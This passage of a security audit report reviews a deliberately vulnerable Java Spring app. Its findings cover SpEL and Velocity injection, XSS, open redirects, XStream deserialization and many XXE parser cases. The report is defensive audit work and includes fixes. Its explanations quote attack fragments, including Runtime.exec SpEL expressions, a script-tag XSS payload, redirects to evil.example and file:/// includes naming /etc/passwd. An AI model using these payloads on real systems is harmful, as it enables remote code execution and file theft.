- **Explanation**: The `template` request parameter is passed directly to `Velocity.evaluate()` with no validation, escaping, or sandboxing. Velocity templates are executable expressions, so an attacker can submit a template that executes arbitrary Java bytecode (e.g., via reflection on `java.lang.Runtime`), achieving remote code execution on the application server. The file's own Javadoc documents this with a working payload that invokes `Runtime.exec()` — the endpoint is designed to be exploitable. Impact: full server compromise, arbitrary command execution, data theft, and lateral movement. The fix is to never pass user input to `Velocity.evaluate()`/`Velocity.mergeTemplate()`; use a sandboxed/safe templating approach or render only trusted templates with untrusted data confined to the context.

No other vulnerabilities were found in this file.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL injection leading to remote code execution in `/spel/vuln1`
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-94 (Improper Control of Generation of Code) / CWE-917 (Expression Language Injection)
- **Evidence**:
```
    @RequestMapping("/spel/vuln1")
    public String spel_vuln1(String value) {
        ExpressionParser parser = new SpelExpressionParser();
        return parser.parseExpression(value).getValue().toString();
    }
```
- **Explanation**: The attacker-controlled `value` parameter is parsed directly as a Spring Expression Language expression and evaluated with the default (full-featured) evaluation context. An attacker can submit a SpEL expression such as `T(java.lang.Runtime).getRuntime().exec('<command>')` to execute arbitrary commands in the application server's JVM, achieving remote code execution. The endpoint is unauthenticated and exposed via `@RestController`.

### [CRITICAL] SpEL injection leading to remote code execution in `/spel/vuln2`
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-94 (Improper Control of Generation of Code) / CWE-917 (Expression Language Injection)
- **Evidence**:
```
    @RequestMapping("spel/vuln2")
    public String spel_vuln2(String value) {
        StandardEvaluationContext context = new StandardEvaluationContext();
        SpelExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(value, new TemplateParserContext());
        Object x = expression.getValue(context);    // trigger vulnerability point
        return x.toString();   // response
    }
```
- **Explanation**: The attacker-controlled `value` is parsed with `TemplateParserContext` (requiring `#{}` wrapping) and evaluated against a `StandardEvaluationContext`, which permits type references and method calls. An attacker can submit `#{T(java.lang.Runtime).getRuntime().exec('<command>')}` to run arbitrary commands on the server. The endpoint is unauthenticated, so any remote client can trigger code execution.

Note: the `/spel/sec` endpoint (line 47-54) uses `SimpleEvaluationContext.forReadOnlyDataBinding()`, which is the intended safe pattern and is not reported.

## src/main/java/org/joychou/controller/URLRedirect.java

### [MEDIUM] Open redirect via `redirect:` view
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```
    @GetMapping("/redirect")
    public String redirect(@RequestParam("url") String url) {
        return "redirect:" + url;
    }
```
- **Explanation**: The `url` parameter is concatenated directly into the redirect target with no validation. An attacker can pass any external URL (e.g. `?url=https://evil.example/phish`) and the app will issue an HTTP redirect to it, enabling phishing, OAuth/SSO redirect abuse, and session/token theft.

### [MEDIUM] Open redirect via user-controlled Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
        String url = request.getParameter("url");
        response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
        response.setHeader("Location", url);
```
- **Explanation**: The `Location` header is set to the raw `url` request parameter, so the application redirects the victim to an attacker-chosen external URL. This is a classic open redirect and can be used for phishing and to harvest credentials/OAuth tokens via forged redirects.

### [MEDIUM] Open redirect via `sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
        String url = request.getParameter("url");
        response.sendRedirect(url); // 302 redirect
```
- **Explanation**: The attacker controls the redirect target verbatim. Passing `?url=https://evil.example/...` makes the app issue a 302 to an arbitrary external site, enabling phishing and credential/token theft.

### [MEDIUM] User-controlled internal forward to arbitrary paths
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-284
- **Evidence**:
```
        String url = request.getParameter("url");
        RequestDispatcher rd = request.getRequestDispatcher(url);
        try {
            rd.forward(request, response);
```
- **Explanation**: The attacker supplies the forward target, so the request is dispatched internally to any path on the application (e.g. `?url=/admin` or an internal-only resource). Because the forward is performed inside the same request after the original routing/filtering has already occurred, URL-based restrictions on the target resource are not reliably re-enforced, letting an unauthenticated user reach internal or restricted pages that are not meant to be directly accessible.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped `xss` parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned verbatim in the response body with no HTML encoding or output context handling. A victim who navigates to `/xss/reflect?xss=<script>alert(1)</script>` (as the in-code comment itself demonstrates) causes the payload to be rendered in the browser, executing attacker-controlled JavaScript in the application's origin — e.g., stealing cookies/session tokens or performing actions as the victim.

### [HIGH] Stored XSS via cookie write and unescaped read-back
- **File**: `src/main/java/org/joychou/controller/XSS.java:42`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}
```
and
```
@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: `/stored/store` persists the attacker-controlled `xss` parameter into a cookie (`xss=<script>alert(1)</script>`), and `/stored/show` reads that cookie back and reflects it unescaped in the response body. Any user who visits `/stored/show` after the cookie is set has the stored payload executed in their browser in the application's origin — a persistent, cross-session XSS that does not require the victim to click a crafted link each time.

### [LOW] Cookie set without HttpOnly/Secure/SameSite attributes
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
```
- **Explanation**: The `Cookie` is created with only a name and value — no `setHttpOnly(true)`, `setSecure(true)`, or `setPath`/same-site attributes. Because the cookie carries attacker-controlled content and is readable by client-side JavaScript, any XSS (including the stored/reflected vectors above) can exfiltrate it, and it is transmitted without a Secure requirement. The missing flags also remove the browser-enforced mitigation that would otherwise limit the impact of script execution.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure deserialization via XStream with AnyTypePermission.ANY
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
```
- **Explanation**: The endpoint reads the raw request body and deserializes attacker-controlled XML using XStream while explicitly granting permission for every type. This removes XStream’s type allowlist, so a crafted XML payload can instantiate arbitrary classes and trigger deserialization gadget chains, leading to remote code execution and other server-side impact. The endpoint does not restrict the request Content-Type or the permitted classes, so any POST body can be processed as XML.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] Arbitrary file read via XMLReaderFactory XXE (`/xmlReader/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The reader is created with default features and no `disallow-doctype-decl` / external-entity restrictions. An unauthenticated attacker POSTs a DOCTYPE-bearing XML body with a general entity referencing `file:///` or an attacker-controlled URL; the parser resolves and expands the entity. `XMLReaderFactory.createXMLReader()` does not apply the hardened JAXP factory defaults, so the classic XXE payload is honored.

### [HIGH] Arbitrary file read via jdom2 SAXBuilder XXE (`/SAXBuilder/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: jdom2's default SAXBuilder allows DTD and external entities. Attacker-controlled XML with a DOCTYPE and external general entity is parsed and expanded, enabling local file disclosure or SSRF against internal services.

### [HIGH] Arbitrary file read via dom4j SAXReader XXE (`/SAXReader/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j's SAXReader is created without any feature restrictions (and the code comment itself notes the fix requires dom4j ≥ 2.1.1 which disables ENTITY). An attacker supplies a DOCTYPE with external entities; the parser resolves them, exposing local files or triggering outbound requests.

### [HIGH] Arbitrary file read via SAXParserFactory XXE (`/SAXParser/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: No features are set on the factory, so the parser runs with default (permissive) entity handling. A DOCTYPE-bearing payload with external general/parameter entities is processed, allowing file disclosure and SSRF.

### [HIGH] Arbitrary file read via Commons Digester XXE (`/Digester/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Digester is instantiated without disabling DOCTYPE or external entities. Attacker-controlled XML with external entities is parsed and expanded, enabling local file read / SSRF.

### [CRITICAL] XXE with direct response exfiltration via DocumentBuilder (`/DocumentBuilder/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
Node node = child.item(j);
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
```
- **Explanation**: The factory is not hardened (no disallow-doctype-decl / external-entity restrictions) and the parsed node values are returned verbatim in the HTTP response body. An attacker POSTs an XXE payload; the entity-expanded file contents are reflected directly in the response — a full, self-contained exfiltration channel with no blind-XXE workaround needed. The endpoint also returns `e.toString()` on failure, leaking internal exception details.

### [CRITICAL] XXE via XInclude with file disclosure (`/DocumentBuilder/xinclude/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude is enabled and no DOCTYPE/entity restrictions are applied. XInclude is not gated by `disallow-doctype-decl` or the external-entity features (it is a parser-level include mechanism), so an attacker supplies `<xi:include href="file:///...">` or an external URL and the parser fetches and inlines the referenced resource. Node values are logged, enabling blind/file-disclosure impact.

### [HIGH] Arbitrary file read via XMLReader from SAXParserFactory (`/XMLReader/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The factory is not configured with hardened features and the resulting XMLReader is parsed without restrictions. An attacker-supplied DOCTYPE with external entities is expanded, enabling local file read / SSRF.

### [HIGH] Arbitrary file read via dom4j DocumentHelper.parseText (`/DocumentHelper/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: dom4j's `parseText` with default settings (comment notes the fix requires dom4j ≥ 2.1.1) resolves external entities. Attacker-controlled XML with a DOCTYPE and external general entity is expanded, exposing local files or triggering outbound requests.

### [HIGH] XXE via XMLBeam @XBRead projection (`/xmlbeam/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    ...
}
@ProjectedPayload
public interface UserPayload {
    @XBRead("//userName")
    String getUserName();
}
```
- **Explanation**: The endpoint binds an attacker-controlled XML body (via the XMLBeam `@XBRead` projection, CVE-2018-1259) and evaluates it. The vulnerable XMLBeam version does not disable DTD/external entities, so a DOCTYPE-bearing payload with external entities is processed, enabling file disclosure / SSRF.

### [MEDIUM] XInclude bypass of the "secure" xinclude endpoint (`/DocumentBuilder/xinclude/sec`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:319`
- **CWE**: CWE-611
- **Evidence**:
```
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
```
- **Explanation**: Although the endpoint sets disallow-doctype-decl and disables external entities, XInclude is a parser-level include mechanism that is not gated by any of those features. `<xi:include href="file:///..."/>` (which requires no DOCTYPE) is still fetched and inlined, so the "secure" endpoint remains exploitable for file disclosure.

### [LOW] Internal exception details reflected to client (`/DocumentBuilder/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:257`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (Exception e) {
    e.printStackTrace();
    logger.error(e.toString());
    return e.toString();
}
```
- **Explanation**: The raw exception string (which can include parser details, internal paths, and stack-adjacent information) is returned to the caller in the HTTP response, aiding attackers in crafting further payloads.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) via uploaded XLSX parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an unauthenticated, unvalidated multipart file and parses it directly into an `XSSFWorkbook`. With Apache POI versions at or below 3.10 (per the file's own comment), the underlying XML parser does not disable external entity processing, so a crafted `.xlsx` (a ZIP of XML parts) containing a `DOCTYPE` with an external entity reference can be used to read arbitrary local files (e.g., `/etc/passwd`, application secrets, or the server's `application.yml`) and exfiltrate them through the returned cell contents, or trigger parser-level resource exhaustion. The attacker needs no credentials — only an HTTP POST to `/ooxml/readxlsx`. The fix is to upgrade POI to 3.15+ (or explicitly disable DTDs/external entities in the parser).

### [MEDIUM] Unbounded multipart upload / no file-type or size validation (resource exhaustion)
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:45`
- **CWE**: CWE-400
- **Evidence**:
```java
public String ooxml_xxe(MultipartFile file) throws IOException {
    XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The handler consumes the uploaded file stream with no size limit, content-type check, or extension validation. An unauthenticated client can submit a very large or deeply nested/zip-bomb-style XLSX, causing high memory/CPU consumption in the parser and degrading or crashing the application (DoS). POI versions below 3.15 also carry a known decompression-bomb DoS. Upload size limits, content-type/extension checks, and POI upgrade are required.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity injection via uploaded XLSX stream
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
        StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The `/readxlsx` endpoint accepts a user-controlled `MultipartFile` and passes its input stream directly to `StreamingReader` without disabling external entities, restricting the parser, or validating the upload. As the file notes, this is the xlsx-streamer XXE pattern affecting versions below 2.1.0. An attacker can upload a crafted `.xlsx`/`.xlsm` containing an external entity reference in `xl/workbook.xml` to make the parser resolve attacker-controlled external resources, potentially disclosing local files or triggering outbound requests/SSRF. The shown code has no authentication or authorization check either, so the endpoint is exposed to any caller that can reach it.

## src/main/java/org/joychou/security/WebSecurityConfig.java



## src/main/resources/logback-online.xml

### [LOW] Unauthenticated JMX exposure of the live log configuration
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-284
- **Evidence**:
```
    <jmxConfigurator/>
```
- **Explanation**: `<jmxConfigurator/>` registers the logback MBeans (root logger, per‑logger level, appenders) with the JMX registry so the logging configuration can be read and changed at runtime. JMX has no built‑in authentication or authorization, and this file does not restrict or secure it. Any process that can reach the MBean server (locally, or over a remote JMX port / agent if the application enables one) can lower logger levels to DEBUG/TRACE — causing sensitive data (tokens, credentials, PII) to be written to the console log — or disable logging. The exposure is conditional on JMX being reachable, but the config itself removes the default "no JMX" posture with no safeguards. Remove the `<jmxConfigurator/>` element, or if runtime management is required, secure the JMX endpoint (authentication, SSL, restricted/no remote port) and restrict access to the MBean server.

_No other vulnerabilities found._
